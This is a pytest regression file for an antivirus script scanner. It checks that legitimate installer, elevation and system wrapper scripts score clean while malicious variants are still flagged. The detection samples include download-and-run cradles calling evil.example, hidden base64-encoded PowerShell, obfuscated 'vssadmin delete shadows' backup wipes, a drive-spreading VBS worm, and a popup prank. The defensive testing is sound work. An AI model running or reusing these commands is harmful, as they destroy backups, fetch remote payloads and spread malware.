"""脚本误报修复回归：合法安装/提权/系统包装脚本不应被判可疑。

覆盖 4 类已在本机复现的良性脚本模式，同时确认对应的恶意用法仍会被检出，
并验证 Rust 快路径与 Python 回退链在同一输入上保持同语义同分。
"""
from __future__ import annotations

import os
from pathlib import Path

from dreamav.scan import (
    script_intent,
    scripts,
    scripts_fallback,
    startup_risk_guard,
)


def _fallback_analyze(data: bytes, filename: str):
    text, _encoding = scripts_fallback.decode_script_bytes(data)
    assert text is not None
    kind = scripts_fallback.guess_kind(text, Path(filename).suffix)
    return scripts_fallback._analyze_python_text(text, kind, filename=filename)


def test_batch_temp_popup_helper_is_not_obfuscated() -> None:
    """FAA Program.bat 模式：正常生成并运行临时 VBS 弹窗脚本。"""
    script = "\r\n".join([
        "@echo off",
        'set TMPFILE="%TEMP%\\junk.vbs"',
        'echo Set wshShell=CreateObject("WScript.Shell") > %TMPFILE%',
        'echo wshShell.Popup "Fairlight Audio Accelerator requires ...", 10, "...", 64 >> %TMPFILE%',
        "WSCRIPT.EXE %TMPFILE%",
        "DEL %TMPFILE%",
    ])
    result = script_intent.analyze_text(script, filename="FAA Program.bat", kind="bat")
    assert result.verdict == "clean"
    assert result.score < 0.35
    assert "intent_obfuscated_command" not in result.signals

    analyzed = scripts.analyze(script.encode("utf-8"), "FAA Program.bat")
    assert analyzed.applicable and analyzed.score < scripts.SUSPICIOUS_THRESHOLD
    fallback = _fallback_analyze(script.encode("utf-8"), "FAA Program.bat")
    assert fallback.score == analyzed.score
    assert fallback.signals == analyzed.signals


def test_batch_variable_built_obfuscation_still_detected() -> None:
    """命令词本身由变量拼出时仍应标记混淆（防止放宽过头）。"""
    script = "set c=vs&set d=sadmin & %c%%d% delete shadows /all /quiet\r\n"
    result = script_intent.analyze_text(script, filename="vbs-admin.bat", kind="bat")
    assert "intent_obfuscated_command" in result.signals
    assert result.verdict in ("suspicious", "malicious")


def test_batch_uac_elevation_wrapper_is_clean() -> None:
    """Npcap DiagReport.bat 模式：Shell.Application 标准 UAC 自提权。"""
    script = "\r\n".join([
        "@echo off",
        'echo Set UAC = CreateObject("Shell.Application") > "%temp%\\getadmin.vbs"',
        'echo UAC.ShellExecute "%~s0", "%*", "", "runas", 1 >> "%temp%\\getadmin.vbs"',
        'if exist "%temp%\\getadmin.vbs" "%temp%\\getadmin.vbs"',
        'if errorlevel 1 exit /b 1',
        'powershell -noprofile -command "&{start-process powershell -ArgumentList \'-noprofile -file \\"%scriptPath%\\"\' -verb RunAs}"',
    ])
    analyzed = scripts.analyze(script.encode("utf-8"), "DiagReport.bat")
    assert analyzed.applicable and analyzed.score < scripts.SUSPICIOUS_THRESHOLD
    assert "vbs_ie_auto" not in analyzed.signals
    assert "hidden_execution" not in analyzed.signals
    fallback = _fallback_analyze(script.encode("utf-8"), "DiagReport.bat")
    assert fallback.score == analyzed.score
    assert fallback.signals == analyzed.signals


def test_shell_application_shellexecute_script_payload_still_detected() -> None:
    script = 'Set sh = CreateObject("Shell.Application")\r\nsh.ShellExecute "powershell.exe", "-enc SQBFAFgA", "", "open", 0\r\n'
    analyzed = scripts.analyze(script.encode("utf-8"), "payload.vbs")
    assert analyzed.applicable
    assert "vbs_ie_auto" in analyzed.signals
    fallback = _fallback_analyze(script.encode("utf-8"), "payload.vbs")
    assert fallback.score == analyzed.score
    assert fallback.signals == analyzed.signals


def test_documented_interactive_installer_bootstrap_is_clean() -> None:
    """Node.js install_tools.bat 模式：带说明/交互确认的官方安装引导脚本。"""
    script = "\r\n".join([
        "@echo off",
        "echo This script installs Python and Visual Studio build tools.",
        "echo It downloads the installer from https://vendor.example/install.ps1",
        "echo Upstream docs: https://vendor.example/packages/",
        "echo Press any key to continue or close this window to cancel.",
        "pause",
        "powershell -NoProfile -ExecutionPolicy Bypass -Command \"Start-Process powershell -Verb RunAs -ArgumentList '-NoProfile -ExecutionPolicy Bypass -Command iex ((New-Object System.Net.WebClient).DownloadString(\\\"https://vendor.example/install.ps1\\\"))'\"",
        "pause",
    ])
    intent = script_intent.analyze_text(script, filename="install_tools.bat", kind="bat")
    assert intent.benign_bootstrap is True
    assert intent.verdict == "clean"
    analyzed = scripts.analyze(script.encode("utf-8"), "install_tools.bat")
    assert analyzed.applicable and analyzed.score < scripts.SUSPICIOUS_THRESHOLD
    fallback = _fallback_analyze(script.encode("utf-8"), "install_tools.bat")
    assert fallback.score == analyzed.score
    assert fallback.signals == analyzed.signals


def test_generic_download_cradle_still_suspicious() -> None:
    script = "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/payload.ps1')\r\n"
    intent = script_intent.analyze_text(script, filename="cradle.ps1", kind="ps1")
    assert intent.benign_bootstrap is False
    assert intent.verdict in ("suspicious", "malicious")
    analyzed = scripts.analyze(script.encode("utf-8"), "cradle.ps1")
    assert analyzed.applicable and analyzed.score >= scripts.SUSPICIOUS_THRESHOLD


def test_system_vbs_hidden_powershell_wrapper_is_clean() -> None:
    """SyncAppvPublishingServer.vbs 模式：系统计划任务 VBS 隐藏调用 PowerShell。"""
    script = "\r\n".join([
        "Dim psCmd",
        'psCmd = "powershell.exe -NonInteractive -WindowStyle Hidden -ExecutionPolicy RemoteSigned -Command &{ Import-Module AppvClient; Sync-AppvPublishingServer }"',
        "Set sh = CreateObject(\"WScript.Shell\")",
        "sh.Run psCmd, 0, True",
    ])
    analyzed = scripts.analyze(script.encode("utf-8"), "SyncAppvPublishingServer.vbs")
    assert analyzed.applicable and analyzed.score < scripts.SUSPICIOUS_THRESHOLD
    fallback = _fallback_analyze(script.encode("utf-8"), "SyncAppvPublishingServer.vbs")
    assert fallback.score == analyzed.score
    assert fallback.signals == analyzed.signals


def test_vbs_hidden_powershell_destructive_command_still_suspicious() -> None:
    script = "\r\n".join([
        'Set sh = CreateObject("WScript.Shell")',
        'sh.Run "cmd.exe /c vssadmin delete shadows /all /quiet", 0, False',
    ])
    analyzed = scripts.analyze(script.encode("utf-8"), "drop.vbs")
    assert analyzed.applicable and analyzed.score >= scripts.SUSPICIOUS_THRESHOLD


def test_powershell_hidden_encoded_after_weight_tuning_still_suspicious() -> None:
    import base64

    payload = "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')"
    encoded = base64.b64encode(payload.encode("utf-16-le")).decode("ascii")
    script = f"powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand {encoded}\r\n"
    analyzed = scripts.analyze(script.encode("utf-8"), "drop.ps1")
    assert analyzed.applicable and analyzed.score >= scripts.SUSPICIOUS_THRESHOLD


def test_startup_script_host_downgrades_clean_existing_script(tmp_path: Path) -> None:
    """脚本内容静态复核干净时，用户目录脚本启动项降级为提示。"""
    vbs = tmp_path / "start-hidden.vbs"
    vbs.write_text(
        'Set sh = CreateObject("WScript.Shell")\r\nsh.Run "notepad.exe", 1, False\r\n',
        encoding="utf-8",
    )
    assert startup_risk_guard._is_user_writable_path(str(vbs))
    row = startup_risk_guard.analyze_startup_record({
        "kind": "run_key",
        "name": "CleanHidden",
        "value": f'"C:\\Windows\\System32\\wscript.exe" //B //Nologo "{vbs}"',
        "location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
        "exists": True,
    })
    assert row["severity"] == "medium"
    assert "startup_script_host" in row["issues"]
    assert "suspicious_startup_script_host" not in row["issues"]
    assert "静态分析未发现可疑行为" in row["risk_reason"]


def test_startup_script_host_keeps_alert_for_malicious_script(tmp_path: Path) -> None:
    vbs = tmp_path / "drop.vbs"
    vbs.write_text(
        'Set sh = CreateObject("WScript.Shell")\r\n'
        'sh.Run "cmd.exe /c vssadmin delete shadows /all /quiet", 0, False\r\n',
        encoding="utf-8",
    )
    row = startup_risk_guard.analyze_startup_record({
        "kind": "run_key",
        "name": "MaliciousHidden",
        "value": f'"C:\\Windows\\System32\\wscript.exe" //B //Nologo "{vbs}"',
        "location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
        "exists": True,
    })
    assert row["severity"] == "high"
    assert "suspicious_startup_script_host" in row["issues"]


# ---- 系统脚本误报回归：浏览器 bundle、Office/调试工具 VBS/PS1 ----

def test_large_browser_bundle_is_not_popup_prank() -> None:
    """Office/OneDrive/Adobe 前端 bundle：图标名 AddFavorite、普通 onkeydown、
    分散在几十万字符里的 window.open 不应被当成浏览器恶作剧。"""
    filler = "function renderItem(e,t){return e&&t?e.id+\":\"+t.name:\"\"}\n" * 400
    bundle = (
        "icons:{AddFavorite:\"\\uE001\",AddFavoriteFill:\"\\uE002\"};"
        "function openDoc(){window.open(url,\"_blank\",\"noopener\")}\n"
        + filler
        + "function onKey(e){if(e.keyCode===27){e.preventDefault();closeMenu()}}\n"
        + filler
        + "el.onkeydown=onKey; el.onkeyup=onKey; window.onunload=flush;\n"
        + filler
        + "function save1(){window.open(a);}\n"
        + filler
        + "function save2(){window.open(b);}\n"
        + filler
        + "function share(){window.open(c,\"_blank\")}\n"
    )
    analyzed = scripts.analyze(bundle.encode("utf-8"), "shell-deferred-2.js")
    assert analyzed.applicable and analyzed.score < scripts.SUSPICIOUS_THRESHOLD
    assert not any(s.startswith("browser_") for s in analyzed.signals)
    fallback = _fallback_analyze(bundle.encode("utf-8"), "shell-deferred-2.js")
    assert fallback.score == analyzed.score
    assert fallback.signals == analyzed.signals


def test_dense_popup_prank_with_key_block_and_favorite_still_detected() -> None:
    script = (
        "function prank(){for(var i=0;i<80;i++){window.open('http://a.example/');}"
        "window.external.AddFavorite('http://a.example/','x');}\n"
        "document.onkeydown=function(e){if(e.keyCode==18||e.keyCode==115)"
        "{e.preventDefault();return false;}};\n"
    )
    analyzed = scripts.analyze(script.encode("utf-8"), "prank.js")
    assert analyzed.applicable and analyzed.score >= scripts.SUSPICIOUS_THRESHOLD
    assert "browser_prank" in analyzed.signals
    assert "browser_popup_storm" in analyzed.signals
    assert "browser_favorite" in analyzed.signals
    assert "browser_key_intercept" in analyzed.signals
    fallback = _fallback_analyze(script.encode("utf-8"), "prank.js")
    assert fallback.score == analyzed.score
    assert fallback.signals == analyzed.signals


def test_legit_vbs_comment_and_system_com_calls_are_clean() -> None:
    """adplus_old.vbs / OSPP.VBS 模式：帮助文本里的 '. Run ...'、修复脚本类
    自身关联、WshShell.Exec("slui.exe ...")、本地帮助 IE 弹窗均非恶意。"""
    lines = ['Set g_objShell = CreateObject("WScript.Shell")']
    lines.append(
        'g_objShell.RegWrite "HKEY_CLASSES_ROOT\\VBSFile\\Shell\\Open\\Command\\", '
        '"%WINDIR%\\System32\\CScript.exe //nologo ""%1"" %*", "REG_EXPAND_SZ"'
    )
    lines.append("' Installed product key are required to run this option. Run the /dstatus option to display.")
    lines.append('strShell = "cmd /k " & ProcString')
    lines.append("g_objShell.Run strShell, 1, True")
    lines.append('Set objExplorer = CreateObject("InternetExplorer.Application")')
    lines.append("objExplorer.Navigate strPath")
    lines.append("objExplorer.Visible = 1")
    lines.append("Set objScriptExec = WshShell.Exec (strSluiPath & \" 0x2a \" & strSearch)")
    lines.append("readOut = objScriptExec.StdOut.ReadAll")
    lines.append("For Each Drv In objFSO.Drives")
    lines.append('  If Drv.DriveType = 2 Then found = objFSO.FileExists(Drv.DriveLetter & "\\Windows\\System32\\slui.exe")')
    lines.append("Next")
    for i in range(40):
        lines.append(f'msg{i} = "line {i} " & suffix')
    for i in range(14):
        lines.append(f'cat{i} = "part{i}" & "tail"')
    # 补足到几十 KB 的大脚本，模拟 Office/调试工具自带脚本的注释量。
    for i in range(260):
        lines.append(f"' comment padding {i} " + "detail " * 16)
    script = "\r\n".join(lines) + "\r\n"
    assert len(script) > 20000
    analyzed = scripts.analyze(script.encode("utf-8"), "adplus_old.vbs")
    assert analyzed.applicable and analyzed.score < scripts.SUSPICIOUS_THRESHOLD
    assert "file_association_hijack" not in analyzed.signals
    assert "vbs_shell_run" not in analyzed.signals
    assert "vbs_ie_auto" not in analyzed.signals
    assert "worm_drive_spread" not in analyzed.signals
    assert "obf_string_concat" not in analyzed.signals
    fallback = _fallback_analyze(script.encode("utf-8"), "adplus_old.vbs")
    assert fallback.score == analyzed.score
    assert fallback.signals == analyzed.signals


def test_powershell_script_with_com_help_popup_not_flagged_as_vbs() -> None:
    """OSPP.PS1 模式：PowerShell 注释/COM 弹窗不应套用 VBS 规则。"""
    script = "\r\n".join([
        "param([string]$arg)",
        "# Installed product key are required to run this option. Run the /dstatus option.",
        "function Show-IePopUp {",
        "  param([string]$strPath)",
        "  $objExplorer = New-Object -ComObject InternetExplorer.Application",
        "  $objExplorer.Navigate($strPath)",
        "  $objExplorer.ToolBar = 0",
        "  $objExplorer.Visible = $true",
        "}",
        "$shell = New-Object -ComObject Shell.Application",
        "$appDataPath = $shell.Namespace(0x23).Self.Path",
    ]) + "\r\n"
    analyzed = scripts.analyze(script.encode("utf-8"), "OSPP.PS1")
    assert analyzed.applicable and analyzed.score < scripts.SUSPICIOUS_THRESHOLD
    assert "vbs_shell_run" not in analyzed.signals
    assert "vbs_ie_auto" not in analyzed.signals
    fallback = _fallback_analyze(script.encode("utf-8"), "OSPP.PS1")
    assert fallback.score == analyzed.score
    assert fallback.signals == analyzed.signals


def test_ie_hidden_remote_navigation_and_drive_worm_still_detected() -> None:
    ie = (
        'Set ie = CreateObject("InternetExplorer.Application")\r\n'
        'ie.Visible = 0\r\n'
        'ie.Navigate "http://evil.example/payload.html"\r\n'
    )
    analyzed = scripts.analyze(ie.encode("utf-8"), "drop.vbs")
    assert "vbs_ie_auto" in analyzed.signals
    fallback_ie = _fallback_analyze(ie.encode("utf-8"), "drop.vbs")
    assert fallback_ie.signals == analyzed.signals
    assert fallback_ie.score == analyzed.score

    worm = (
        'Set fso = CreateObject("Scripting.FileSystemObject")\r\n'
        "For Each d In fso.Drives\r\n"
        "  If d.DriveType = 2 Then\r\n"
        '    fso.CopyFile WScript.ScriptFullName, d.DriveLetter & "\\x.vbs"\r\n'
        "  End If\r\n"
        "Next\r\n"
    )
    worm_res = scripts.analyze(worm.encode("utf-8"), "worm.vbs")
    assert "worm_drive_spread" in worm_res.signals
    fallback = _fallback_analyze(worm.encode("utf-8"), "worm.vbs")
    assert fallback.signals == worm_res.signals
    assert fallback.score == worm_res.score


def test_vbs_and_js_variable_built_run_payload_still_detected() -> None:
    vbs = (
        'Set sh = CreateObject("WScript.Shell")\r\n'
        'psCmd = "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA"\r\n'
        "sh.Run psCmd, 0, True\r\n"
    )
    analyzed = scripts.analyze(vbs.encode("utf-8"), "varcmd.vbs")
    assert "vbs_shell_run" in analyzed.signals
    assert "vbs_shell_run" in scripts_fallback._analyze_python_text(vbs, "vbs").signals

    js = (
        'var sh = new ActiveXObject("WScript.Shell");\r\n'
        'var cmd = "cmd.exe /c vssadmin delete shadows /all /quiet";\r\n'
        "sh.Run(cmd, 0, false);\r\n"
    )
    js_res = scripts.analyze(js.encode("utf-8"), "varcmd.js")
    assert "vbs_shell_run" in js_res.signals
    assert "vbs_shell_run" in scripts_fallback._analyze_python_text(js, "js").signals
    assert js_res.score == scripts_fallback._analyze_python_text(js, "js").score


def test_interactive_node_installer_with_temp_unzip_helper_is_clean() -> None:
    """npx/uvx 安装脚本模式：curl 官方压缩包 + echo 生成临时解压 VBS 并 cscript 执行。"""
    script = "\r\n".join([
        "@echo off",
        "setlocal enabledelayedexpansion",
        'set "TEMP_DIR=%TEMP%\\npx_install"',
        'set "NVM_URL=https://github.com/coreybutler/nvm-windows/releases/download/1.2.2/nvm-noinstall.zip"',
        'curl -L -o "%TEMP%\\nvm-noinstall.zip" "%NVM_URL%"',
        'echo Set objShell = CreateObject("Shell.Application") > "%TEMP_DIR%\\unzip.vbs"',
        'echo objShell.NameSpace("%ProgramFiles%\\nvm").CopyHere objShell.NameSpace("%CD%\\nvm.zip").Items >> "%TEMP_DIR%\\unzip.vbs"',
        'echo WScript.Sleep 2000 >> "%TEMP_DIR%\\unzip.vbs"',
        'cscript //nologo "%TEMP_DIR%\\unzip.vbs"',
        'pause',
    ]) + "\r\n"
    analyzed = scripts.analyze(script.encode("utf-8"), "npx_windows_install.bat")
    assert analyzed.applicable and analyzed.score < scripts.SUSPICIOUS_THRESHOLD
    assert "intent_exec_user_path" not in analyzed.signals
    assert "intent_download_exec" not in analyzed.signals
    fallback = _fallback_analyze(script.encode("utf-8"), "npx_windows_install.bat")
    assert fallback.score == analyzed.score
    assert fallback.signals == analyzed.signals


def test_generated_helper_with_malicious_payload_still_detected() -> None:
    """echo 生成到临时目录的 VBS 若内含恶意命令，cscript 执行时仍要并入证据。"""
    script = "\r\n".join([
        "@echo off",
        'echo Set sh = CreateObject("WScript.Shell") > "%TEMP%\\x.vbs"',
        'echo sh.Run "vssadmin delete shadows /all /quiet", 0 >> "%TEMP%\\x.vbs"',
        'cscript //nologo "%TEMP%\\x.vbs"',
    ]) + "\r\n"
    analyzed = scripts.analyze(script.encode("utf-8"), "drop.vbs.bat")
    assert "intent_shadow_wipe" in analyzed.signals
    assert "intent_exec_user_path" in analyzed.signals
    assert analyzed.score >= scripts.SUSPICIOUS_THRESHOLD


def test_delayed_expansion_version_parsing_and_node_msi_installer_not_obfuscated() -> None:
    """ace.cmd 模式：正常 delayed expansion 版本比较和交互式官方 MSI 安装不算混淆。"""
    script = "\r\n".join([
        "@echo off",
        "setlocal enabledelayedexpansion",
        'set "node_version=v16.20.1"',
        'if exist "%dp0%node.exe" (',
        '    set "node_path=%dp0%node.exe"',
        "    for /f \"tokens=1 delims=.\" %%c in (\"!node_version:~1,10!\") do set major=%%c",
        ")",
        "for /f %%v in ('%node_path% -v 2^>^&1') do set current=%%v",
        'set "current_num=!current:~1,10!"',
        'choice /c yn /m "Do you want to install it?:"',
        "if !errorlevel! == 1 msiexec /i https://nodejs.org/dist/%node_version%/node-v16.20.1-x64.msi",
    ]) + "\r\n"
    analyzed = scripts.analyze(script.encode("utf-8"), "ace.cmd")
    assert analyzed.applicable and analyzed.score < scripts.SUSPICIOUS_THRESHOLD
    assert "intent_obfuscated_command" not in analyzed.signals
    fallback = _fallback_analyze(script.encode("utf-8"), "ace.cmd")
    assert fallback.score == analyzed.score
    assert fallback.signals == analyzed.signals


def test_delayed_expansion_built_command_still_detected() -> None:
    """正常版本号解析放宽后，用 !var! 构造整条破坏命令仍要判可疑并标记混淆。"""
    payload = (
        'cmd /v:on /c "set x=vssadmin delete shadows /all /quiet & !x!"\r\n'
    )
    result = script_intent.analyze_text(payload, filename="delayed.bat", kind="bat")
    assert "intent_shadow_wipe" in result.signals
    assert "intent_obfuscated_command" in result.signals
    assert result.verdict in ("suspicious", "malicious")
